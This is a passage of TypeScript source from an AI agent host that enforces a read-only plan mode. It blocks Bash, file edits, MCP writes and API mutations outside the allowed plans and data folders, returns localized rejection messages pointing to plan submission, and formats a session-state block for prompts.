          // Target path extracted but not in any allowed folder - give specific error with helpful hint
          debug(`[Mode] Write target "${targetPath}" is not in plans or data folder`);
          const pathHint = options?.plansFolderPath ? getPathHint(targetPath, options.plansFolderPath, options?.dataFolderPath) : null;
          const lines = [
            `Write blocked (${READ_ONLY_MODE_LABEL} mode) - target not in allowed folders:`,
            ``,
            `  Target: ${targetPath}`,
          ];
          if (options?.plansFolderPath) {
            lines.push(`  Plans:  ${options.plansFolderPath}`);
          }
          if (options?.dataFolderPath) {
            lines.push(`  Data:   ${options.dataFolderPath}`);
          }
          if (pathHint) {
            lines.push(``, pathHint);
          }
          const plansHint = options?.plansFolderPath ? `For plans, write to: ${options.plansFolderPath}` : null;
          const dataHint = options?.dataFolderPath ? `For data output, write to: ${options.dataFolderPath}` : null;
          lines.push(
            ``,
            `Allowed paths in ${READ_ONLY_MODE_LABEL} mode:`,
            ...[plansHint, dataHint].filter(Boolean).map(p => `• ${p}`),
            `• Or write the changes into a plan and submit it via SubmitPlan for approval`,
            `• Or ask the user to turn off ${READ_ONLY_MODE_LABEL} mode (${config.shortcutHint}) to enable writes anywhere`
          );
          return {
            allowed: false,
            reason: lines.join('\n'),
          };
        }
      }

      // Return detailed error message explaining exactly why the command was blocked
      return {
        allowed: false,
        reason: formatBashRejectionMessage(rejection, config),
      };
    }
    // No command provided - block with generic message
    return {
      allowed: false,
      reason: `Bash command is missing or invalid. Submit your plan via SubmitPlan for approval, or turn off ${READ_ONLY_MODE_LABEL} mode (${config.shortcutHint}) to run it.`,
    };
  }

  // Handle Write/Edit/MultiEdit/NotebookEdit - allow if targeting plans folder or allowedWritePaths
  if (toolName === 'Write' || toolName === 'Edit' || toolName === 'MultiEdit' || toolName === 'NotebookEdit') {
    const input = toolInput as Record<string, unknown> | null;
    const filePath = (input?.file_path ?? input?.notebook_path) as string | undefined;

    if (filePath) {
      // Check plans folder exception
      if (options?.plansFolderPath) {
        debug(`[Mode] Checking plans folder exception: path="${filePath}", plansDir="${options.plansFolderPath}"`);
        if (isPathWithinDirectory(filePath, options.plansFolderPath)) {
          debug(`[Mode] Allowing ${toolName} to plans folder`);
          return { allowed: true };
        }
      }

      // Check data folder exception
      if (options?.dataFolderPath && isPathWithinDirectory(filePath, options.dataFolderPath)) {
        debug(`[Mode] Allowing ${toolName} to data folder`);
        return { allowed: true };
      }

      // Check allowedWritePaths from permissions config
      if (config.allowedWritePaths && config.allowedWritePaths.length > 0) {
        if (matchesAllowedWritePath(filePath, config.allowedWritePaths)) {
          debug(`[Mode] Allowing ${toolName} via allowedWritePaths`);
          return { allowed: true };
        }
      }

      // Not in plans/data folder and not in allowedWritePaths - provide detailed rejection
      if (options?.plansFolderPath || options?.dataFolderPath) {
        debug(`[Mode] ${toolName} target "${filePath}" not in allowed folders or allowedWritePaths`);
        const pathHint = options?.plansFolderPath ? getPathHint(filePath, options.plansFolderPath, options?.dataFolderPath) : null;
        const lines = [
          `${toolName} blocked (${READ_ONLY_MODE_LABEL} mode) - target not in allowed folders:`,
          ``,
          `  Target: ${filePath}`,
        ];
        if (options?.plansFolderPath) {
          lines.push(`  Plans:  ${options.plansFolderPath}`);
        }
        if (options?.dataFolderPath) {
          lines.push(`  Data:   ${options.dataFolderPath}`);
        }
        if (pathHint) {
          lines.push(``, pathHint);
        }
        const plansHint = options?.plansFolderPath ? `For plans, write to: ${options.plansFolderPath}` : null;
        const dataHint = options?.dataFolderPath ? `For data output, write to: ${options.dataFolderPath}` : null;
        lines.push(
          ``,
          `Allowed paths in ${READ_ONLY_MODE_LABEL} mode:`,
          ...[plansHint, dataHint].filter(Boolean).map(p => `• ${p}`),
          `• Or write the changes into a plan and submit it via SubmitPlan for approval`,
          `• Or ask the user to turn off ${READ_ONLY_MODE_LABEL} mode (${config.shortcutHint}) to enable writes anywhere`
        );
        return {
          allowed: false,
          reason: lines.join('\n'),
        };
      }
    }
  }

  // Blocked tools (Write, Edit, MultiEdit, NotebookEdit)
  if (config.blockedTools.has(toolName)) {
    return {
      allowed: false,
      reason: getBlockReasonWithConfig(toolName, config)
    };
  }

  // Handle MCP tools - allow read-only, block write operations
  if (toolName.startsWith('mcp__')) {
    // Always allow documentation tools (read-only, always available)
    if (toolName.startsWith('mcp__polo-ai-docs__')) {
      return { allowed: true };
    }

    // Handle session-scoped tools - derive safe-mode behavior from canonical session-tools-core metadata
    if (toolName.startsWith('mcp__session__')) {
      // POO-356 Plan A Step 3a — permission parity for the use_tool dispatcher
      // entry: the dispatcher itself is fail-closed ('block' in the canonical
      // registry, so it can never ride the blanket safe-allow set below).
      // Instead of classifying the envelope, UNWRAP it and re-classify the
      // REAL inner tool with the inner args through this same mode logic —
      // Explore mode allows `use_tool({name: get_session_info})` exactly when
      // it would allow `mcp__session__get_session_info` directly, and blocks
      // `use_tool({name: set_session_labels})` exactly when it would block
      // the direct call. Unwrap failures (bad input, unknown/non-session
      // names, stringified arguments, recursive dispatch) deny outright.
      // Termination: unwrap rejects `use_tool`/`load_tools` as inner names,
      // so the recursion below cannot re-enter this branch on use_tool again.
      if (toolName === USE_TOOL_TOOL_NAME_PREFIXED) {
        const unwrapped = unwrapUseToolInvocation(toolInput, bare => SESSION_TOOL_NAMES.has(bare));
        if (!unwrapped.ok) {
          debug(`[Mode] Blocking use_tool dispatch (${unwrapped.reason})`);
          return { allowed: false, reason: unwrapped.message };
        }
        debug(`[Mode] use_tool dispatch → re-classifying inner tool ${unwrapped.bareName}`);
        return shouldAllowToolInMode(`mcp__session__${unwrapped.bareName}`, unwrapped.args, gate, options);
      }

      // SAFE-MODE CLASSIFICATION IS PERMISSION, NOT VISIBILITY: the lookup
      // must classify the CANONICAL allow set (allowRequestUserInput: true).
      // Whether request_user_input is VISIBLE on this turn is already
      // enforced by the toolset assembly + the host-side capability
      // re-check; a tool that was invoked must be classified by its real
      // safeMode metadata, or safe mode would block a tool the canonical
      // metadata marks `allow`. render_ui / generate_app join the canonical
      // set for the same reason (their visibility is gated separately via
      // allowRenderUi / allowGenerateApp). project_context_* join too: their
      // visibility is the toolset-assembly gate (allowProjectContext) plus the
      // handler's per-call facade re-auth — omitting the flag here silently
      // drops them from this set, and safe mode would block a project-bound
      // turn's read-only search/read as a session "write" (POO-214).
      const safeAllowedSessionTools = getSessionSafeAllowedToolNames({
        prefix: 'mcp__session__',
        includeDeveloperFeedback: FEATURE_FLAGS.developerFeedback,
        allowRequestUserInput: true,
        allowRenderUi: true,
        allowGenerateApp: true,
        allowProjectContext: true,
        // POO-486 P1-4: the connector read tools ride the PER-FAMILY flags
        // (search/fetch are safeMode 'allow'; the put tools are 'block' and
        // must NOT join this set). Classification is PERMISSION, not
        // visibility — all three families classify here so an invoked tool is
        // judged by its real safeMode metadata regardless of its family's
        // per-turn visibility verdict.
        allowFeishuConnectorTools: true,
        allowDingtalkConnectorTools: true,
        allowWecomConnectorTools: true,
        // POO-349 U2b: classify the CANONICAL allow set (includeLoadTools:
        // true) — safe-mode classification is permission, not visibility.
        // Whether load_tools is advertised on a turn is the toolset-assembly
        // gate; a session that invoked it must be classified by its real
        // safeMode metadata ('allow'), or Explore mode would block the very
        // tool the on-demand flow requires. This also means Explore mode
        // never pops the Ask-mode authorization dialog for load_tools.
        includeLoadTools: true,
        // POO-503: the automations_* tools classify here too (all three are
        // safeMode 'allow'). Classification is PERMISSION, not visibility —
        // the visible surface follows the delegation facade
        // (allowProjectAutomations). This explicit true is a DECLARATION
        // that the classification allow-set includes these three tools,
        // nothing more: getSessionToolDefs defaults the visibility flag to
        // true, so omitting it here would not drop them from this set
        // anyway.
        allowProjectAutomations: true,
        // POO-533 (H3): the delegate tool is safeMode 'allow' (the brain is
        // read-only) — classification is PERMISSION, not visibility. Without
        // this declaration Explore mode would refuse an invoked delegate as
        // a session "configuration change", the exact opposite of PM-01.
        allowDelegate: true,
        // POO-566 D4: request_plan_mode is safeMode 'allow' (it only asks) —
        // classification is PERMISSION, not visibility. The tool must stay
        // invocable under the plan overlay itself (a model asking to ENTER
        // plan mode can never be a session "configuration change").
        allowPlanModeRequest: true,
        // POO-667 C0: the 13 capability tools classify here so an invoked
        // tool is judged by its REAL safeMode metadata regardless of its
        // per-turn visibility verdict (classification is PERMISSION, not
        // visibility — reads are 'allow', project/member writes are 'block'
        // and still hit the generic card, and the two high-risk connector
        // lifecycle tools are 'allow' because their confirmation is the
        // dedicated high-risk card, never the generic session-config block).
        allowPoloCapabilities: true,
        // POO-260 批 3 真机修复（P1-① 终轮必修）：memory_search 是 safeMode
        // 'allow' 的只读检索（readOnly: true）——分类是权限不是可见性。漏
        // 声明会让 safe mode 把它当会话「写」拦：ask 模式每次检索弹确认卡
        // （PROMPT mcp_mutation）、计划叠加层开着直接 BLOCK session-config
        // （POO-214 教训同款：漏声明＝只读检索被当写入拦）。
        allowMemoryTools: true,
      });

      if (safeAllowedSessionTools.has(toolName)) {
        return { allowed: true };
      }

      // Write/auth/admin session tools - blocked while the plan overlay is on
      // D8 (POO-566): the rejection guides the model to submit its plan for
      // approval OR have the user turn the plan switch off.
      return {
        allowed: false,
        reason: localizedBlockReason(
          'mode.blockReason.sessionConfig',
          'Session configuration changes are blocked in {{mode}} mode. Submit your plan via SubmitPlan for approval, or turn off {{mode}} mode ({{shortcut}}) to create, update, or delete sources and agents.',
          { mode: config.displayName, shortcut: config.shortcutHint },
        )
      };
    }

    // Handle API tools exposed via MCP (mcp__<source>__api_<name>)
    // These need endpoint-level permission checks, not just MCP read-only patterns
    if (toolName.includes('__api_')) {
      const input = toolInput as Record<string, unknown> | null;
      const method = (input?.method as string) || 'GET';
      const path = input?.path as string | undefined;
      if (isApiCallAllowedWithConfig(method, path, config)) {
        return { allowed: true };
      }
      return {
        allowed: false,
        reason: localizedBlockReason(
          'mode.blockReason.apiCall',
          'API {{method}} {{path}} is blocked in {{mode}} mode. Submit your plan via SubmitPlan for approval, or turn off {{mode}} mode ({{shortcut}}) to make changes.',
          { method, path: path ?? '', mode: config.displayName, shortcut: config.shortcutHint },
        )
      };
    }

    if (isReadOnlyMcpToolWithConfig(toolName, config)) {
      return { allowed: true };
    }
    return {
      allowed: false,
      reason: localizedBlockReason(
        'mode.blockReason.mcpWrite',
        'MCP write operations are blocked in {{mode}} mode. Submit your plan via SubmitPlan for approval, or turn off {{mode}} mode ({{shortcut}}) to make changes.',
        { mode: config.displayName, shortcut: config.shortcutHint },
      )
    };
  }

  // Handle API tools - allow GET, block mutations unless endpoint is whitelisted
  if (toolName.startsWith('api_')) {
    const input = toolInput as Record<string, unknown> | null;
    const method = (input?.method as string) || 'GET';
    const path = input?.path as string | undefined;
    if (isApiCallAllowedWithConfig(method, path, config)) {
      return { allowed: true };
    }
    return {
      allowed: false,
      reason: localizedBlockReason(
        'mode.blockReason.apiCall',
        'API {{method}} {{path}} is blocked in {{mode}} mode. Submit your plan via SubmitPlan for approval, or turn off {{mode}} mode ({{shortcut}}) to make changes.',
        { method, path: path ?? '', mode: config.displayName, shortcut: config.shortcutHint },
      )
    };
  }

  // Default: allow other tools not explicitly handled
  return { allowed: true };
}

/**
 * Localized block reason for permission-mode tool blocking.
 *
 * These reasons surface in the chat as system/tool-error messages, so they
 * must speak the user's language: what was blocked, why, and how to switch
 * modes. Resolves `mode.blockReason.*` through the shared i18n instance
 * (initialized by every host process at boot); falls back to the English
 * template when i18n is unavailable (unit tests, CLI edge paths) so the
 * copy is never a bare i18n key. Interpolation params match the previous
 * inline templates: {{mode}} / {{shortcut}} / {{tool}} / {{method}} / {{path}}.
 *
 * POO-566 D8: the {{mode}} param in these reasons is ALWAYS the plan
 * overlay's display name, and the locale-parity gate requires every pack to
 * carry the {{mode}} placeholder — so the VALUE is localized per language
 * through the `mode.planDisplayName` key (en/de/es/pl/hu: Plan, zh-Hans:
 * 计划, ja: 計画) instead of rewriting the packs without the placeholder.
 * zh-Hans therefore reads 计划模式下…关闭计划模式…, never the mixed-script
 * 「关闭 Plan 模式」.
 */
function localizedBlockReason(key: string, fallback: string, params: Record<string, unknown> = {}): string {
  let translated: unknown
  try {
    const localizedParams = { ...params }
    // POO-566 review P2: the {{mode}} VALUE substitution is scoped to the plan
    // overlay's display name (READ_ONLY_MODE_LABEL). Any other mode name must
    // pass through untouched — mode.planDisplayName is not a generic mode-name
    // dictionary.
    if (localizedParams.mode === READ_ONLY_MODE_LABEL) {
      const localizedMode = i18n.t('mode.planDisplayName', { defaultValue: localizedParams.mode })
      if (typeof localizedMode === 'string' && localizedMode.trim() && localizedMode !== 'mode.planDisplayName') {
        localizedParams.mode = localizedMode
      }
    }
    translated = i18n.t(key, { defaultValue: fallback, ...localizedParams })
  } catch {
    // i18n not initialized in this process — use the English template.
    return interpolate(fallback, params)
  }
  if (typeof translated !== 'string' || !translated.trim() || translated === key) {
    return interpolate(fallback, params)
  }
  // Collapse artifacts from empty interpolations (e.g. missing API path).
  return translated.replace(/[ \t]{2,}/g, ' ').trim();
}

function interpolate(template: string, params: Record<string, unknown>): string {
  return template.replace(/\{\{(\w+)\}\}/g, (match, name: string) => {
    const value = params[name]
    return value === undefined ? match : String(value)
  }).replace(/[ \t]{2,}/g, ' ').trim();
}

/**
 * Get a user-friendly message explaining why a tool is blocked (using config)
 *
 * D8 (POO-566): these blocked-tool rejections — like the detailed Bash/Write
 * plans/data write rejections above — guide the model to submit its plan via
 * SubmitPlan for approval, or to have the user turn the Plan switch off.
 */
function getBlockReasonWithConfig(toolName: string, config: ToolCheckConfig): string {
  const modeParams = { mode: config.displayName, shortcut: config.shortcutHint };

  if (toolName === 'Bash') {
    return localizedBlockReason('mode.blockReason.bash', 'Bash commands are blocked in {{mode}} mode. Submit your plan via SubmitPlan for approval, or turn off {{mode}} mode ({{shortcut}}) to run commands.', modeParams);
  }
  if (toolName === 'Write' || toolName === 'Edit' || toolName === 'MultiEdit') {
    return localizedBlockReason('mode.blockReason.fileEdit', 'File modifications are blocked in {{mode}} mode. Submit your plan via SubmitPlan for approval, or turn off {{mode}} mode ({{shortcut}}) to make changes.', modeParams);
  }
  if (toolName.startsWith('mcp__')) {
    return localizedBlockReason('mode.blockReason.mcpWrite', 'MCP write operations are blocked in {{mode}} mode. Submit your plan via SubmitPlan for approval, or turn off {{mode}} mode ({{shortcut}}) to make changes.', modeParams);
  }
  if (toolName.startsWith('api_')) {
    return localizedBlockReason('mode.blockReason.apiMutation', 'API mutations are blocked in {{mode}} mode. Submit your plan via SubmitPlan for approval, or turn off {{mode}} mode ({{shortcut}}) to make changes.', modeParams);
  }
  return localizedBlockReason('mode.blockReason.tool', '{{tool}} is blocked in {{mode}} mode. Submit your plan via SubmitPlan for approval, or turn off {{mode}} mode ({{shortcut}}) to use this tool.', { ...modeParams, tool: toolName });
}

/**
 * Create a hook return value that blocks a tool.
 * Returns the correct SDK format for PreToolUse hook blocking.
 *
 * The reason is prefixed with "[ERROR]" so the Codex model can distinguish
 * blocked tool calls from successful ones. See the detailed comment on
 * errorResponse() in packages/session-tools-core/src/response.ts for the
 * full explanation of the OpenAI Responses API limitation.
 *
 * @param reason - The reason for blocking (from shouldAllowToolInMode)
 */
export function blockWithReason(reason: string) {
  return {
    continue: false,
    decision: 'block' as const,
    reason: `[ERROR] ${reason}`,
  };
}

// ============================================================
// Session State Context (for user messages)
// ============================================================

/**
 * Get the current session state for prompt injection
 */
export function getSessionState(sessionId: string): { permissionMode: PermissionMode } {
  return {
    permissionMode: getPermissionMode(sessionId),
  };
}

/**
 * Format session state as a lightweight XML block for injection into user messages.
 * Always includes the plans folder path so agent knows where plans are stored.
 */
export function formatSessionState(
  sessionId: string,
  options?: { plansFolderPath?: string; dataFolderPath?: string; consumeModeChangeUserSignal?: boolean }
): string {
  const diagnostics = getPermissionModeDiagnostics(sessionId);

  // Use canonical user-facing mode tokens to avoid terminology drift.
  const modeName = toCanonicalPermissionMode(diagnostics.permissionMode);
  let result = `<session_state>\nsessionId: ${sessionId}\npermissionMode: ${modeName}`;

  if (diagnostics.transitionDisplay) {
    result += `\nmodeTransition: ${diagnostics.transitionDisplay}`;
  }
  result += `\nmodeChangedBy: ${diagnostics.lastChangedBy}`;
  result += `\nmodeChangedAt: ${diagnostics.lastChangedAt}`;
  result += `\nmodeVersion: ${diagnostics.modeVersion}`;

  const transitionLabel = diagnostics.transitionDisplay ?? `Unknown -> ${PERMISSION_MODE_CONFIG[diagnostics.permissionMode].displayName}`;
  result += `\nmodeChangeSummary: Last mode change by ${diagnostics.lastChangedBy} at ${diagnostics.lastChangedAt} (${transitionLabel}, modeVersion=${diagnostics.modeVersion})`;

  // POO-565: surface the plan overlay only when it is on (read-only enforced).
  if (diagnostics.planMode) {
    result += '\nplanMode: true';
  }

  if (diagnostics.userModeSignalPending) {
    result += '\nmodeChangeUserSignal: The user changed mode manually. Apply this mode immediately for this turn.';

    if (options?.consumeModeChangeUserSignal) {
      consumeUserModeSignal(sessionId);
    }
  }

  // Always include plans folder path so agent knows where plans are stored
  if (options?.plansFolderPath) {
    result += `\nplansFolderPath: ${options.plansFolderPath}`;
  }

  // Include data folder path so agent knows where transform_data output goes
  if (options?.dataFolderPath) {
    result += `\ndataFolderPath: ${options.dataFolderPath}`;
  }

  result += '\n</session_state>';
  return result;
}
